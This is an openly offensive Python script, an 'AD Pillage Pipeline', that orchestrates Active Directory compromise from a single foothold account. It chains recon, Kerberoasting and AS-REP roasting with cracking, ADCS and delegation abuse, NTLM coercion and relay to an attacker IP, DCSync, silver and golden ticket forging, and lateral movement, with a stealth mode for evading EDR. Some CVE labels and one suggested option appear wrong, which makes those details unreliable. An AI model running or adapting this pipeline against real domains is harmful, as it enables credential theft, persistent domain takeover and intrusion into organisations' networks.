#!/usr/bin/env python3
"""
AD Pillage Pipeline — Automated Active Directory escalation
Repositório: ~/Tools/Scripts/custom/ad-pillage/

Attack path priority (baseado em writeups HTB S8):
  adcs → delegation → acl → kerb → asrep → coerce → gmsa → dcsync → golden → lateral
"""
import sys
import click
from pathlib import Path
from rich.console import Console
from rich.panel import Panel
from rich.table import Table

from lib.opsec import console, print_mode_banner, gate, LSASS_WARNING
from lib import recon, kerberos, creds, lateral, adcs, coerce, acl, delegation
from lib import mssql, utils

# Todas as fases em ordem de prioridade de ataque
PHASES_ALL = [
    "timesync",     # ntpdate/faketime antes de Kerberos (crítico)
    "recon",        # bloodhound-python + LDAP signing check
    "pre2k",        # pre-2000 computer accounts (senha = hostname)
    "timeroast",    # CVE-2020-23064 — NT hash via NTP sem autenticação
    "adcs",         # certipy — caminho mais rápido para DA
    "delegation",   # getST / RBCD
    "badsuccessor", # CVE-2025-62215 — dMSA abuse em Windows Server 2025
    "acl",          # GenericWrite → Shadow Credentials, WriteDACL
    "kerb",         # Kerberoasting
    "asrep",        # AS-REP Roasting
    "mssql",        # MSSQL linked servers, xp_cmdshell, xp_dirtree coercion
    "coerce",       # PetitPotam/coerce_plus + ntlmrelayx/krbrelayx
    "gmsa",         # gMSA password dump (gMSADumper + nxc --gmsa)
    "dcsync",       # GATE 1
    "silver",       # Silver Ticket (via service account hash)
    "golden",       # GATE 2
    "lateral",      # WMIExec / PsExec
]


@click.command(context_settings={"help_option_names": ["-h", "--help"]})
@click.option("-d", "--domain", required=True, help="FQDN do domínio (ex: corp.local)")
@click.option("--dc", required=True, help="IP do Domain Controller")
@click.option("-u", "--user", required=True, help="Usuário comprometido")
@click.option("-p", "--password", default=None, help="Senha do usuário")
@click.option("-H", "--hash", "ntlm_hash", default=None, help="Hash NTLM (LM:NT ou :NT)")
@click.option("--mode", type=click.Choice(["stealth", "aggressive"]),
              default="stealth", show_default=True,
              help="stealth=com EDR | aggressive=sem EDR")
@click.option("--phase",
              type=click.Choice(PHASES_ALL + ["all"]),
              default="all", show_default=True,
              help="Fase inicial do pipeline")
@click.option("--only",
              type=click.Choice(PHASES_ALL),
              default=None,
              help="Executar APENAS esta fase")
@click.option("--target", default=None, help="IP do alvo para lateral movement")
@click.option("--dc-fqdn", default=None,
              help="FQDN do DC para Golden Ticket (ex: dc01.corp.local)")
@click.option("--attacker-ip", default=None,
              help="IP do Kali para relay/coerção (necessário em --phase coerce)")
@click.option("--adcs-ip", default=None,
              help="IP do servidor ADCS para ESC8 relay")
@click.option("--mssql-host", default=None,
              help="IP do servidor MSSQL para --only mssql")
@click.option("--mssql-linked", default=None,
              help="Nome do linked server MSSQL (ex: DC02.corp.local)")
@click.option("--badsuccessor-target", default=None,
              help="Conta alvo para BadSuccessor/dMSA (CVE-2025-62215, ex: Administrator@corp.local)")
@click.option("--no-crack", is_flag=True, default=False,
              help="Pular cracking automático com hashcat")
@click.option("--loot-dir", default="./loot", show_default=True,
              help="Diretório base de output")
@click.option("--dry-run", is_flag=True, default=False,
              help="Exibir comandos sem executar")
def main(domain, dc, user, password, ntlm_hash, mode, phase, only,
         target, dc_fqdn, attacker_ip, adcs_ip,
         mssql_host, mssql_linked, badsuccessor_target,
         no_crack, loot_dir, dry_run):
    """
    AD Pillage Pipeline — Recon → ADCS/Delegation/ACL → Kerb → DCSync → Golden Ticket.

    \b
    Exemplos:
      # Pipeline completo, modo stealth
      pillage.py -d corp.local --dc 10.0.0.1 -u jsmith -p Password123

      # Só ADCS (certipy) — caminho mais rápido para DA
      pillage.py -d corp.local --dc 10.0.0.1 -u jsmith -p Pass --only adcs

      # A partir de DCSync com hash NTLM
      pillage.py -d corp.local --dc 10.0.0.1 -u Administrator -H :HASH --phase dcsync

      # NTLM Relay + PetitPotam
      pillage.py -d corp.local --dc 10.0.0.1 -u jsmith -p Pass \\
        --only coerce --attacker-ip 10.10.14.5 --adcs-ip 10.0.0.2

      # Dry-run completo
      pillage.py -d corp.local --dc 10.0.0.1 -u jsmith -p Pass --dry-run
    """
    if not password and not ntlm_hash:
        console.print("[red][-] Informe -p (senha) ou -H (hash NTLM).[/red]")
        sys.exit(1)

    loot_path = Path(loot_dir) / domain
    loot_path.mkdir(parents=True, exist_ok=True)

    print_mode_banner(mode)
    if dry_run:
        console.print("[bold yellow][DRY-RUN] Nenhum comando será executado.[/bold yellow]\n")
    console.print(f"[dim]Domínio: {domain} | DC: {dc} | Usuário: {user} | Modo: {mode}[/dim]")
    console.print(f"[dim]Loot: {loot_path.resolve()}[/dim]\n")
    console.print(f"[dim]{LSASS_WARNING}[/dim]\n")

    # Fases a executar
    if only:
        phases = [only]
    elif phase == "all":
        phases = PHASES_ALL
    else:
        idx = PHASES_ALL.index(phase)
        phases = PHASES_ALL[idx:]

    # ─── Estado compartilhado ────────────────────────────────────────────────
    users_file: Path | None = None
    bh_dir: Path | None = None
    kerb_hash_file: Path | None = None
    asrep_hash_file: Path | None = None
    hash_map: dict[str, str] = {}
    domain_sid: str | None = None
    golden_ccache: Path | None = None
    st_ccache: Path | None = None
    adcs_vulns: dict = {}

    # ─── FASE: TIMESYNC ──────────────────────────────────────────────────────
    if "timesync" in phases:
        console.print(Panel("[bold]Fase: Time Sync (Kerberos)[/bold]", style="blue"))
        console.print("[dim]    Kerberos rejeita tickets com clock skew > 5 min.[/dim]")
        utils.sync_time(dc, dry_run)

    # ─── FASE: RECON ─────────────────────────────────────────────────────────
    if "recon" in phases:
        console.print(Panel("[bold]Fase: Recon[/bold]", style="blue"))
        bh_dir = recon.run_bloodhound(
            domain, dc, user, password, ntlm_hash,
            loot_path, mode, dry_run
        )
        users_file = recon.dump_users_file(bh_dir, loot_path)
        # LDAP signing check — pré-requisito para relay
        utils.check_ldap_signing(dc, dry_run)

    # ─── FASE: TIMEROAST ─────────────────────────────────────────────────────
    if "timeroast" in phases:
        console.print(Panel("[bold]Fase: Timeroast (CVE-2020-23064)[/bold]", style="blue"))
        console.print("[dim]    NTP port 123 — NT hash de contas pré-2000 sem autenticação.[/dim]")
        tr_file = kerberos.timeroast(dc, domain, user, password, ntlm_hash, loot_path, dry_run)
        if tr_file:
            out_cracked = loot_path / "cracked" / "timeroast_cracked.txt"
            out_cracked.parent.mkdir(parents=True, exist_ok=True)
            kerberos.crack_hashes(tr_file, 31300, out_cracked, dry_run, no_crack)

    # ─── FASE: PRE2K ─────────────────────────────────────────────────────────
    if "pre2k" in phases:
        console.print(Panel("[bold]Fase: Pre-2000 Computer Accounts[/bold]", style="blue"))
        console.print("[dim]    Senha padrão = nome do computador em lowercase (ex: SERVER01$ → server01)[/dim]")
        pre2k_results = utils.enum_pre2k(
            domain, dc, user, password, ntlm_hash, loot_path, dry_run
        )
        if pre2k_results:
            console.print(f"[bold red][!] {len(pre2k_results)} conta(s) pré-2000 vulneráveis![/bold red]")

    # ─── FASE: ADCS ──────────────────────────────────────────────────────────
    if "adcs" in phases:
        console.print(Panel("[bold]Fase: ADCS (certipy)[/bold]", style="red"))
        adcs_vulns = adcs.enumerate_adcs(
            domain, dc, user, password, ntlm_hash, loot_path, dry_run
        )
        # ESC1 — auto-explorar se template detectado
        esc1 = adcs_vulns.get("ESC1", [])
        if esc1:
            console.print(f"\n[bold red][!] ESC1 detectado em: {esc1[0]}[/bold red]")
            console.print("[dim]    Use: pillage.py --only adcs-esc1 --adcs-template <TEMPLATE> --adcs-ca <CA>[/dim]")

    # ─── FASE: DELEGATION ────────────────────────────────────────────────────
    if "delegation" in phases:
        console.print(Panel("[bold]Fase: Delegation Abuse[/bold]", style="red"))
        if bh_dir:
            d_targets = delegation.find_delegation_targets(bh_dir)
            # Constrained delegation auto-abuse se encontrado
            for item in d_targets.get("constrained", [])[:3]:
                console.print(f"\n[yellow][!] Constrained delegation: {item['computer']} → {item['spn']}[/yellow]")
                console.print(f"[dim]    getST: pillage.py --only delegation --target-spn {item['spn']}[/dim]")
        else:
            console.print("[dim]    Execute --phase recon primeiro para carregar BloodHound data.[/dim]")

    # ─── FASE: BADSUCCESSOR ──────────────────────────────────────────────────
    if "badsuccessor" in phases:
        console.print(Panel("[bold]Fase: BadSuccessor (CVE-2025-62215)[/bold]", style="red"))
        console.print("[dim]    dMSA delegation abuse — Windows Server 2025 only.[/dim]")
        if badsuccessor_target:
            bs_ccache = delegation.badsuccessor(
                domain, dc, user, password, ntlm_hash,
                badsuccessor_target, loot_path, dry_run
            )
            if bs_ccache:
                st_ccache = bs_ccache
        else:
            console.print("[yellow][!] BadSuccessor: use --badsuccessor-target <ACCOUNT> (ex: Administrator@corp.local)[/yellow]")

    # ─── FASE: ACL ───────────────────────────────────────────────────────────
    if "acl" in phases:
        console.print(Panel("[bold]Fase: ACL Abuse[/bold]", style="red"))
        if bh_dir:
            acl_edges = acl.check_acl_edges(bh_dir)
            # gMSA integrado aqui (requer permissão de leitura)
        else:
            console.print("[dim]    Execute --phase recon primeiro.[/dim]")

    # ─── FASE: KERBEROASTING ─────────────────────────────────────────────────
    if "kerb" in phases:
        console.print(Panel("[bold]Fase: Kerberoasting[/bold]", style="blue"))
        kerb_hash_file = kerberos.kerberoast(
            domain, dc, user, password, ntlm_hash,
            loot_path, mode, dry_run
        )
        if kerb_hash_file:
            out_cracked = loot_path / "cracked" / "kerberoast_cracked.txt"
            out_cracked.parent.mkdir(parents=True, exist_ok=True)
            kerberos.crack_hashes(kerb_hash_file, 13100, out_cracked, dry_run, no_crack)

    # ─── FASE: AS-REP ROASTING ───────────────────────────────────────────────
    if "asrep" in phases:
        console.print(Panel("[bold]Fase: AS-REP Roasting[/bold]", style="blue"))
        asrep_hash_file = kerberos.asrep_roast(
            domain, dc, users_file, loot_path, dry_run
        )
        if asrep_hash_file:
            out_cracked = loot_path / "cracked" / "asrep_cracked.txt"
            out_cracked.parent.mkdir(parents=True, exist_ok=True)
            kerberos.crack_hashes(asrep_hash_file, 18200, out_cracked, dry_run, no_crack)

    # ─── FASE: COERCE + RELAY ────────────────────────────────────────────────
    if "coerce" in phases:
        console.print(Panel("[bold]Fase: NTLM Coercion + Relay[/bold]", style="red"))
        if not attacker_ip:
            console.print("[red][-] --attacker-ip obrigatório para coerce.[/red]")
        else:
            relay_proc = None
            if adcs_ip:
                # ESC8: relay para ADCS
                relay_proc = coerce.ntlm_relay_to_adcs(
                    attacker_ip, adcs_ip, adcs_ip, loot_path, dry_run
                )
            elif target:
                # SMB relay para alvo
                relay_proc = coerce.ntlm_relay_to_smb(
                    attacker_ip, target, loot_path, dry_run
                )

            if relay_proc or dry_run:
                # coerce_plus cobre mais vetores que PetitPotam isolado
                coerce.nxc_coerce_plus(attacker_ip, dc, domain, user, password, ntlm_hash, dry_run)
                coerce.petitpotam(attacker_ip, dc, domain, user, password, dry_run)
                if relay_proc:
                    input("\n[Enter] quando cert/loot for capturado para encerrar relay...")
                    coerce.stop_relay(relay_proc)
                pfx = coerce.parse_relay_cert(loot_path)
                if pfx:
                    cert_result = adcs.cert_auth(domain, dc, pfx, loot_path, dry_run)
                    if cert_result.get("nt_hash"):
                        hash_map["Administrator"] = cert_result["nt_hash"]

    # ─── FASE: MSSQL ─────────────────────────────────────────────────────────
    if "mssql" in phases:
        console.print(Panel("[bold]Fase: MSSQL Exploitation[/bold]", style="red"))
        host = mssql_host or dc
        console.print(f"[dim]    Host: {host} | Linked server: {mssql_linked or 'nenhum'}[/dim]")
        linked = mssql.enum_linked_servers(host, domain, user, password, ntlm_hash, dry_run)
        if linked or dry_run:
            mssql.check_sysadmin(host, domain, user, password, ntlm_hash, mssql_linked, dry_run)
            if attacker_ip:
                mssql.xp_dirtree_coerce(
                    host, domain, user, password, ntlm_hash,
                    attacker_ip, mssql_linked, dry_run
                )
            else:
                console.print("[dim]    Para xp_dirtree coercion: adicionar --attacker-ip[/dim]")

    # ─── FASE: GMSA ──────────────────────────────────────────────────────────
    if "gmsa" in phases:
        console.print(Panel("[bold]Fase: gMSA Dump[/bold]", style="blue"))
        # Tenta gMSADumper.py primeiro, fallback para nxc --gmsa
        gmsa_hashes = acl.gmsa_dump(
            domain, dc, user, password, ntlm_hash, loot_path, dry_run
        )
        if not gmsa_hashes and not dry_run:
            console.print("[dim]    Tentando fallback: nxc ldap --gmsa...[/dim]")
            gmsa_hashes = acl.gmsa_dump_nxc(
                domain, dc, user, password, ntlm_hash, loot_path,
                use_kerberos=False, dry_run=dry_run
            )
        hash_map.update(gmsa_hashes)

    # ─── GATE 1: DCSYNC ──────────────────────────────────────────────────────
    if "dcsync" in phases:
        summary = [
            f"Domínio: {domain} | DC: {dc}",
            f"Modo: {'um usuário por vez' if mode == 'stealth' else 'dump completo'}",
            "Event IDs: 4662 (DS-Replication-Get-Changes), 4756",
        ]
        if not dry_run and not gate("DCSync — Extração de hashes do DC", summary):
            _print_summary(loot_path, hash_map, golden_ccache)
            sys.exit(0)

        console.print(Panel("[bold]Fase: DCSync[/bold]", style="red"))
        hash_map.update(creds.dcsync(
            domain, dc, user, password, ntlm_hash,
            loot_path, mode, dry_run
        ))
        domain_sid = creds.get_domain_sid(
            domain, dc, user, password, ntlm_hash, dry_run
        )

    # ─── FASE: SILVER TICKET ─────────────────────────────────────────────────
    if "silver" in phases:
        console.print(Panel("[bold]Fase: Silver Ticket[/bold]", style="red"))
        console.print("[dim]    Requer: hash NTLM de service account (mssqlsvc, http, cifs).[/dim]")
        console.print("[dim]    Vantagem: sem comunicação com DC, difícil de detectar.[/dim]")
        if not domain_sid and not dry_run:
            domain_sid = creds.get_domain_sid(domain, dc, user, password, ntlm_hash, dry_run)
        # Tentar com hashes de service accounts coletados (ex: mssqlsvc)
        for svc, nt in hash_map.items():
            if svc.lower() not in ("krbtgt", "administrator"):
                spn_target = target or dc
                console.print(f"[yellow][*] Silver Ticket para {svc} → cifs/{spn_target}[/yellow]")
                creds.create_silver_ticket(
                    domain, dc, nt,
                    domain_sid or "S-1-5-21-0-0-0",
                    spn=f"cifs/{spn_target}",
                    impersonate="Administrator",
                    loot_dir=loot_path,
                    dry_run=dry_run,
                )
                break
        else:
            console.print("[dim]    Nenhum hash de service account disponível ainda. Execute após DCSync ou coleta MSSQL.[/dim]")

    # ─── GATE 2: GOLDEN TICKET ───────────────────────────────────────────────
    if "golden" in phases:
        krbtgt_nt = hash_map.get("krbtgt")
        if not krbtgt_nt and not dry_run:
            console.print("[red][-] Hash krbtgt não encontrado. Execute --phase dcsync primeiro.[/red]")
            _print_summary(loot_path, hash_map, golden_ccache)
            sys.exit(1)

        summary = [
            f"krbtgt NT hash: {krbtgt_nt or '<dry-run>'}",
            f"Domain SID: {domain_sid or '<dry-run>'}",
            "Validade: 10 anos. Revogar: resetar krbtgt DUAS vezes.",
        ]
        if not dry_run and not gate("Golden Ticket — Persistência máxima", summary):
            _print_summary(loot_path, hash_map, golden_ccache)
            sys.exit(0)

        console.print(Panel("[bold]Fase: Golden Ticket[/bold]", style="red"))
        golden_ccache = creds.create_golden_ticket(
            domain,
            krbtgt_nt or "PLACEHOLDER",
            domain_sid or "S-1-5-21-0-0-0",
            loot_path,
            dry_run,
        )

    # ─── FASE: LATERAL ───────────────────────────────────────────────────────
    if "lateral" in phases:
        console.print(Panel("[bold]Fase: Lateral Movement[/bold]", style="blue"))
        if golden_ccache and (dc_fqdn or dry_run):
            lateral.use_golden_ticket(
                golden_ccache, domain, dc_fqdn or f"dc.{domain}", dry_run
            )
        elif st_ccache:
            console.print(f"[cyan]    export KRB5CCNAME={st_ccache}[/cyan]")
            console.print(f"[dim]    impacket-wmiexec -k -no-pass {domain}/Administrator@{target or dc}[/dim]")
        elif target:
            admin_nt = hash_map.get("Administrator")
            lateral.move_lateral(
                domain, target, "Administrator",
                password=None,
                ntlm_hash=f":{admin_nt}" if admin_nt else ntlm_hash,
                mode=mode, dry_run=dry_run,
            )
        else:
            console.print("[yellow][!] Lateral: informe --target <IP> ou --dc-fqdn <FQDN>.[/yellow]")

    _print_summary(loot_path, hash_map, golden_ccache)


def _print_summary(loot_path: Path, hash_map: dict, golden_ccache: Path | None) -> None:
    console.print(Panel("[bold green]Pipeline concluído[/bold green]", style="green"))
    console.print(f"[green]Loot em: {loot_path.resolve()}[/green]")

    if hash_map:
        tbl = Table(title="Hashes coletados", show_header=True)
        tbl.add_column("Conta", style="cyan")
        tbl.add_column("NT Hash", style="white")
        for acct, nt in hash_map.items():
            tbl.add_row(acct, nt)
        console.print(tbl)

    if golden_ccache and golden_ccache.exists():
        console.print(f"\n[bold]Golden Ticket:[/bold] {golden_ccache}")
        console.print(f"  [cyan]export KRB5CCNAME={golden_ccache}[/cyan]")

    # Attack path sugerido com base nos artefatos
    loot_dir = loot_path
    hints = []
    if (loot_dir / "adcs").exists():
        hints.append("certipy auth se PFX disponível em loot/adcs/")
    if (loot_dir / "tickets").exists():
        hints.append("impacket-wmiexec/psexec -k com KRB5CCNAME")
    if hints:
        console.print("\n[dim]Próximos passos sugeridos:[/dim]")
        for h in hints:
            console.print(f"  [dim]→ {h}[/dim]")


if __name__ == "__main__":
    main()
